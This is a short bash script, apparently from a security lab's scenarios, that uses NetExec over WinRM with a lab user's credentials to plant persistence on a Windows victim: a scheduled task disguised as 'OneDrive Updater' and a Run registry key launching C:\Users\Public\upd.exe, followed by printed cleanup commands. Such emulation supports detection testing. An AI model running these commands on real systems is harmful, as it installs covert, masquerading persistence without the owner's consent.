#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
nxc winrm "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS" -x \
  'schtasks.exe /create /tn "OneDrive Updater" /tr C:\Users\Public\upd.exe /sc onlogon /f'
nxc winrm "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS" -x \
  'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\Users\Public\upd.exe /f'
echo "cleanup: schtasks /delete /tn \"OneDrive Updater\" /f ; reg delete HKCU\\...\\Run /v Updater /f (lab_reset.yml does this)"
